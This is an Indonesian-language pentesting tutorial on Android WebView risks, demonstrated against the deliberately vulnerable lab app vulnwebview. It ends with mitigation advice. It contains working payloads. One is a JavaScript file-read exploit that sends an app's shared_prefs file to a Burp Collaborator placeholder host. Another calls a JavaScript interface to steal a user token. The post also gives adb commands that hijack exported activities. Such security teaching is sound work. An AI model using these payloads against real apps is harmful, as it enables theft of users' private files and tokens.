---
title: Exposing Android WebView Security Risks
date: '2024-05-14T01:53:26+07:00'
lastmod: '2026-12-14T03:00:00+07:00'
url: /exposing-android-webview-security-risks/
author: Danang Avan Maulana
categories:
- Android
- Infosec
- Mobile Pentest
tags:
- Android Pentest
- Infosec
- WebView
description: 'Membedah risiko keamanan WebView di Android, yaitu exported WebView, akses file universal, JavaScript, dan JavaScript interface, lengkap dengan praktik eksploitasi dan mitigasinya.'
wp_id: 4630
cover:
  image: Blue-Futuristic-Cyber-Security-Presentation.png
  alt: Exposing Android WebView Security Risks
  relative: true
authors:
- dalpan
---

WebView adalah komponen yang memungkinkan aplikasi menampilkan konten web di dalam aplikasi itu sendiri. Dengan WebView, developer bisa menyisipkan bagian dari situs web ke aplikasi mobile sehingga pengalaman pengguna terasa lebih mulus. Komponen serupa ada di Android maupun iOS.

Di Android, kelas `WebView` adalah turunan dari kelas `View` yang menampilkan halaman web sebagai bagian dari layout activity, tanpa tombol navigasi dan address bar seperti browser biasa.

Karena WebView memuat konten web, termasuk JavaScript, di dalam konteks aplikasi, konfigurasi yang keliru bisa menimbulkan risiko serius. Saat melakukan *Android assessment*, perhatikan pengaturan WebView berikut:

- setAllowContentAccess
- setAllowFileAccess
- setAllowFileAccessFromFileURLs
- setAllowUniversalAccessFromFileURLs
- setJavaScriptEnabled
- addJavascriptInterface

Untuk praktik, saya memakai aplikasi latihan [Vulnerable WebView](https://github.com/t4kemyh4nd/vulnwebview) dan menyerang WebView-nya secara manual.

![](Screenshot_1.png)

### Exported WebView

Sebelum menguji, pastikan dulu aplikasi target memang memakai WebView.

Karena WebView berada di dalam activity, kita perlu mendekompilasi APK untuk memeriksa `AndroidManifest.xml` dan kode activity-nya. Di sini saya memakai *jadx-gui*.

Selanjutnya periksa komponen yang diekspor. Sebuah komponen bisa diakses aplikasi lain jika:

- komponen tersebut secara eksplisit memakai atribut `android:exported="true"`, atau
- pada aplikasi yang menargetkan Android 11 (API 30) ke bawah, komponen memiliki `<intent-filter>` tanpa atribut `android:exported`, sehingga otomatis dianggap diekspor. Sejak Android 12, atribut ini wajib ditulis eksplisit.

![](Screenshot_2.png)

Di aplikasi ini, beberapa activity yang memuat WebView, yaitu `SupportWebView`, `RegistrationWebView`, dan `MainActivity`, diekspor secara eksplisit.

![SupportWebView](Screenshot_3.png)

Terlihat bahwa fungsi `loadWebView` memuat URL dari string yang diambil langsung dari intent, tanpa validasi.

![](Screenshot_4.png)

Artinya, aplikasi lain di perangkat bisa mengirim intent ke activity ini dengan URL pilihannya, dan WebView aplikasi target akan memuat URL tersebut. Inilah yang disebut *WebView hijacking*.

### Exploitation

Untuk simulasi, saya mengirim intent ke komponen tersebut dengan ADB. Di skenario nyata, intent yang sama dikirim oleh aplikasi berbahaya.

```
adb shell am start -n com.tmh.vulnwebview/.RegistrationWebView --es reg_url https://tegalsec.org
```

![](Screenshot_5.png)

Setelah menjalankan perintah tersebut, bisa dilihat bahwa tampilan dari https://tegalsec.org muncul pada halaman registrasi aplikasi tersebut.

![](Screenshot_6.png)

*Catatan: intent di atas langsung menyebut nama komponen (explicit intent). Untuk komponen yang hanya bisa dijangkau lewat intent-filter, kirim intent dengan action atau data yang cocok dengan filter tersebut.*

### setAllowUniversalAccessFromFileURLs enabled for WebView

Jika pengaturan ini aktif, halaman yang dimuat dari `file://` boleh mengakses konten dari *origin* mana pun, termasuk file lokal lain. Penyerang bisa membaca file lokal dengan JavaScript lalu mengirimnya ke server miliknya. Pengaturan ini sudah *deprecated* dan bernilai `false` secara default sejak Android 4.1, jadi hanya berbahaya jika developer sengaja mengaktifkannya.

Jika WebView-nya juga diekspor, risikonya jauh lebih besar, karena penyerang bisa mencuri file privat aplikasi seperti shared preferences dan database.

### Exploitation

Berikut exploit JavaScript untuk *arbitrary file read*, dengan Burp Collaborator sebagai penerima data:

```
<script>
var url = 'file:///data/data/com.tmh.vulnwebview/shared_prefs/MainActivity.xml'; //local file
function load(url) {
var xhr = new XMLHttpRequest();
xhr.onreadystatechange = function() {
if (xhr.readyState === 4) {
fetch('https://{BURP}/?exfiltrated=' + btoa(xhr.responseText));
}
}
xhr.open('GET', url, true);
xhr.send('');
}
load(url)
</script>
```

![](Screenshot_9.png)

Salin `payload.html` ke `/sdcard` dengan `adb push`, lalu jalankan exploit-nya. Di Android versi baru dengan *scoped storage*, aplikasi target belum tentu bisa membaca `/sdcard`, sehingga di skenario nyata penyerang biasanya memancing aplikasi target menyimpan file payload di direktorinya sendiri.

```
adb shell am start -n com.tmh.vulnwebview/.RegistrationWebView --es reg_url "file:///sdcard/payload.html"
```

![](Screenshot_8.png)

![](Screenshot_10.png)

Burp Collaborator menerima request berisi isi file dalam bentuk base64.

![](Screenshot_11.png)

### JavaScript Enabled with Interface for WebView

Pengaturan ini mengaktifkan JavaScript di WebView (defaultnya nonaktif):

```
webView.getSettings().setJavaScriptEnabled(true);
```

Lalu `addJavascriptInterface` membuat jembatan antara JavaScript di halaman web dan kode Java/Kotlin aplikasi. JavaScript di halaman mana pun yang dimuat WebView itu bisa memanggil method yang diberi anotasi `@JavascriptInterface`. Di Android 4.1 ke bawah, celah ini bahkan bisa berujung RCE lewat *reflection*.

```
webView.addJavascriptInterface(new WebAppInterface(this), "Android");
```

Jika activity-nya diekspor dan URL-nya bisa dikendalikan penyerang, halaman milik penyerang bisa memanggil method tersebut, misalnya untuk mencuri token, selain juga menjalankan XSS.

### Exploitation

WebView di `RegistrationWebView` tidak memakai interface, jadi kita beralih ke activity lain yang memakainya.

![](Screenshot_12.png)

`SupportWebView` mengaktifkan JavaScript dan mendaftarkan interface bernama `Android`. Payload berikut memanggil method `getUserToken()` dari interface tersebut:

```
<script type="text/javascript">
document.write("token: " + Android.getUserToken());
</script>
```

Simpan payload sebagai `payload.html`, jalankan web server lokal, lalu buka aksesnya ke internet dengan ngrok:

```
ngrok http 80
```

![](Screenshot_17.png)

Kirim intent ke `SupportWebView` dengan URL ngrok tadi:

```
adb shell am start -n com.tmh.vulnwebview/.SupportWebView --es support_url "https://{NGROK}/payload.html"
```

![](Screenshot_16.png)

![](0_MTrD7RT2USPjEdme.webp)

Kita juga bisa menjalankan XSS cukup dengan mengganti baris `document.write` dengan payload XSS:

```
<script type="text/javascript">
alert("XSS by Tegalsec");
</script>
```

![](Screenshot_15.png)

Ringkasnya, ada empat risiko WebView yang dibahas di sini:

- Exported WebView (*WebView hijacking*)
- `setAllowUniversalAccessFromFileURLs` aktif (pencurian file)
- `setJavaScriptEnabled` dengan URL yang bisa dikendalikan penyerang (XSS)
- JavaScript interface (pencurian token)

### Mitigasi

- Jangan ekspor activity yang memuat WebView kecuali benar-benar perlu (`android:exported="false"`).
- Validasi URL sebelum dimuat. Izinkan hanya skema `https` dan domain yang sudah ditentukan (*allowlist*).
- Biarkan `setAllowFileAccess`, `setAllowFileAccessFromFileURLs`, dan `setAllowUniversalAccessFromFileURLs` bernilai `false`. Untuk file lokal, gunakan `WebViewAssetLoader`.
- Aktifkan JavaScript hanya jika diperlukan, dan jangan pasang `addJavascriptInterface` di WebView yang bisa memuat konten tak tepercaya.

Referensi:

- [Android security checklist: WebView (Oversecured)](https://oversecured.com/blog/android-security-checklist-webview)
- [Build web apps in WebView (Android Developers)](https://developer.android.com/develop/ui/views/layout/webapps/webview)
- [t4kemyh4nd/vulnwebview](https://github.com/t4kemyh4nd/vulnwebview)
